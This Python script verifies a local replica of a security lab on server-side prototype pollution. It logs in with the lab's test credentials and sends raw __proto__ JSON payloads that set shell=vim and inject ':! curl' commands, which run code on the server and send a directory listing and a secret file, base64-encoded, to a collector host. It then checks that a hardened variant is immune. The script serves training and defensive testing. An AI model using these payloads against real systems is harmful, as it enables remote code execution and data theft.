#!/usr/bin/env python3
"""
Verify: Exfiltrating sensitive data via server-side prototype pollution.

Mirrors the official solution:
  1. Log in as wiener:peter (the lab already grants admin privileges).
  2. Detect the pollution with the "json spaces" gadget: the change-address
     JSON response comes back indented with 10 spaces.
  3. Baseline: POST /admin/jobs -> both maintenance jobs succeed.
  4. RCE probe: pollute Object.prototype.shell='vim' + input=':! curl ...'
     -> the jobs fail (vim exits 1) AND the local Collaborator-style
     collector receives a hit with body 'vim-rce-confirmed'.
  5. Exfiltrate the /home/carlos directory listing (ls -> base64 -> curl).
  6. Exfiltrate the secret file (cat secret -> base64 -> curl).
  7. Submit the decoded secret via /submit-solution -> "Solved" banner.
  8. The secure variant (port 4801) is immune: the same payloads do NOT
     pollute — responses stay compact, jobs keep succeeding, no collector hits.

The __proto__ payloads are sent as RAW JSON strings, exactly like Burp.
The collector is polled with retries because each maintenance job takes a
few seconds (and with 2 tasks you may see 2 identical hits — the jobs run
twice, just like the real lab).
"""
import base64
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "http://127.0.0.1:4800"
SECURE = "http://127.0.0.1:4801"
COLLECTOR = "http://127.0.0.1:4802"

# Raw JSON bodies, built as strings exactly like a Burp Repeater request.
DETECT_BODY = '{"address_line_1":"X","__proto__":{"json spaces":10}}'
PROBE_BODY = ('{"address_line_1":"X","__proto__":{"shell":"vim",'
              '"input":":! curl -d vim-rce-confirmed http://collector:8888/vim-probe\\n"}}')
LS_BODY = ('{"address_line_1":"X","__proto__":{"shell":"vim",'
           '"input":":! ls -lah | base64 | curl -d @- http://collector:8888/ls\\n"}}')
CAT_BODY = ('{"address_line_1":"X","__proto__":{"shell":"vim",'
            '"input":":! cat secret | base64 | curl -d @- http://collector:8888/secret\\n"}}')

# JSON.stringify(..., spaces=10) puts exactly 10 spaces before each key.
INDENT = "\n" + " " * 10 + '"'


def mark(ok):
    return "[OK]" if ok else "[FAIL]"


class Browser:
    def __init__(self, base):
        self.base = base
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar))

    def _open(self, req, timeout=30):
        try:
            with self.opener.open(req, timeout=timeout) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def get(self, path):
        return self._open(urllib.request.Request(self.base + path))

    def post_form(self, path, fields):
        data = urllib.parse.urlencode(fields).encode()
        req = urllib.request.Request(self.base + path, data=data)
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
        return self._open(req)

    def post_json(self, path, raw_body):
        # raw_body is sent byte-for-byte, exactly like Burp Repeater.
        req = urllib.request.Request(self.base + path, data=raw_body.encode())
        req.add_header("Content-Type", "application/json")
        return self._open(req)


def collector_get(path):
    with urllib.request.urlopen(COLLECTOR + path, timeout=10) as r:
        return r.read().decode("utf-8", "replace")


def collector_hits():
    return json.loads(collector_get("/logs"))


def wait_for_hits(path_wanted, tries=15, delay=1.5):
    """Poll the collector logs; vim jobs take a few seconds to land."""
    for _ in range(tries):
        try:
            hits = [h for h in collector_hits() if h.get("path") == path_wanted]
        except Exception:
            hits = []
        if hits:
            return hits
        time.sleep(delay)
    return []


def login_and_scrape(browser):
    """Log in as wiener:peter and scrape csrf + sessionId from /admin."""
    browser.post_form("/login", {"username": "wiener", "password": "peter"})
    st, admin = browser.get("/admin")
    m_csrf = re.search(r'name="csrf" value="([0-9a-f]+)"', admin)
    m_sid = re.search(r'name="sessionId" value="([0-9a-f]+)"', admin)
    ok = st == 200 and "Run maintenance jobs" in admin and bool(m_csrf and m_sid)
    return ok, (m_csrf.group(1) if m_csrf else None), (m_sid.group(1) if m_sid else None)


def run_jobs(browser, csrf, sid):
    body = json.dumps({"csrf": csrf, "sessionId": sid,
                       "tasks": ["db-cleanup", "fs-cleanup"]})
    return browser.post_json("/admin/jobs", body)


def decode_first(hits):
    for h in hits:
        try:
            return base64.b64decode(h.get("body") or "").decode("utf-8", "replace")
        except Exception:
            pass
    return ""


def main():
    checks = {}

    # Start from a clean collector (like a fresh Collaborator poll).
    collector_get("/reset")

    b = Browser(LAB)

    # [1] Login as wiener:peter (admin already granted).
    st, _ = b.post_form("/login", {"username": "wiener", "password": "peter"})
    cookie_set = any(c.name == "session" for c in b.jar)
    checks["login"] = st == 200 and cookie_set
    print(f"[1] Login wiener:peter -> HTTP {st}; session cookie set: {cookie_set} -> {mark(checks['login'])}")

    # [2] Admin panel: the maintenance jobs form (csrf + sessionId scraped).
    admin_ok, csrf, sid = login_and_scrape(b)
    checks["admin"] = admin_ok
    print(f"[2] GET /admin -> maintenance-jobs form reachable, csrf+sessionId scraped -> {mark(admin_ok)}")
    if not admin_ok:
        print("RESULT: RETRY (cannot reach /admin - is the lab container healthy?)")
        return 1

    # [3] Detection gadget: pollute Object.prototype["json spaces"].
    st, body = b.post_json("/my-account/change-address", DETECT_BODY)
    indented = INDENT in body
    checks["detect"] = st == 200 and indented
    print(f"[3] POST change-address __proto__ json spaces -> HTTP {st}; response indented (10 spaces): {indented} -> {mark(checks['detect'])}")

    # [4] Baseline: both maintenance jobs succeed (no shell/input pollution yet).
    st, body = run_jobs(b, csrf, sid)
    results = json.loads(body).get("results", [])
    baseline_ok = st == 200 and len(results) == 2 and all(r.get("success") for r in results)
    checks["baseline"] = baseline_ok
    print(f"[4] Baseline POST /admin/jobs -> HTTP {st}; results: "
          f"{[(r['name'], r['success']) for r in results]} -> {mark(baseline_ok)}")

    # [5] RCE probe: shell=vim + input=':! curl ...' (Collaborator step, locally).
    b.post_json("/my-account/change-address", PROBE_BODY)
    st, body = run_jobs(b, csrf, sid)
    results = json.loads(body).get("results", [])
    jobs_failed = len(results) == 2 and all(not r.get("success") for r in results)
    probe_hits = wait_for_hits("/vim-probe")
    probe_ok = jobs_failed and any(h.get("body") == "vim-rce-confirmed" for h in probe_hits)
    checks["probe"] = probe_ok
    print(f"[5] shell=vim + curl probe -> jobs success: {[r['success'] for r in results]}; "
          f"collector hits on /vim-probe: {len(probe_hits)} (body 'vim-rce-confirmed': "
          f"{any(h.get('body') == 'vim-rce-confirmed' for h in probe_hits)}) -> {mark(probe_ok)}")

    # [6] Exfiltrate the directory listing of /home/carlos.
    b.post_json("/my-account/change-address", LS_BODY)
    run_jobs(b, csrf, sid)
    ls_hits = wait_for_hits("/ls")
    ls_decoded = decode_first(ls_hits)
    ls_ok = bool(ls_hits) and "secret" in ls_decoded
    checks["ls"] = ls_ok
    print(f"[6] ls -lah exfil -> collector hits on /ls: {len(ls_hits)}; "
          f"decoded listing contains 'secret': {'secret' in ls_decoded} -> {mark(ls_ok)}")

    # [7] Exfiltrate the secret file itself.
    b.post_json("/my-account/change-address", CAT_BODY)
    run_jobs(b, csrf, sid)
    secret_hits = wait_for_hits("/secret")
    secret = decode_first(secret_hits).strip()
    secret_ok = bool(secret_hits) and secret != ""
    checks["secret"] = secret_ok
    print(f"[7] cat secret exfil -> collector hits on /secret: {len(secret_hits)}; "
          f"secret = {secret!r} -> {mark(secret_ok)}")

    # [8] Submit the secret via the lab banner.
    b.post_form("/submit-solution", {"answer": secret})
    st, home = b.get("/")
    solved = "Solved - congratulations!" in home
    checks["submit"] = solved
    print(f"[8] POST /submit-solution answer=<secret> -> solved banner on GET /: {solved} -> {mark(solved)}")

    # [9] The secure variant (allowlist merge) is immune to the same payloads.
    s = Browser(SECURE)
    secure_admin, scsrf, ssid = login_and_scrape(s)
    st, body = s.post_json("/my-account/change-address", DETECT_BODY)
    secure_detect = st == 200 and INDENT not in body
    hits_before = len(collector_hits())
    s.post_json("/my-account/change-address", PROBE_BODY)
    st, body = run_jobs(s, scsrf, ssid) if secure_admin else (0, "{}")
    results = json.loads(body).get("results", [])
    secure_jobs = len(results) == 2 and all(r.get("success") for r in results)
    hits_after = len(collector_hits())
    checks["secure"] = secure_detect and secure_jobs and hits_after == hits_before
    print(f"[9] Secure variant: response indented: {not secure_detect} (must be False); "
          f"jobs success: {[r['success'] for r in results]}; "
          f"new collector hits: {hits_after - hits_before} (must be 0) -> {mark(checks['secure'])}")

    print()
    failed = [k for k, v in checks.items() if not v]
    if not failed:
        print("RESULT: SOLVED")
        return 0
    print("RESULT: RETRY - failing steps: " + ", ".join(failed))
    return 1


if __name__ == "__main__":
    sys.exit(main())
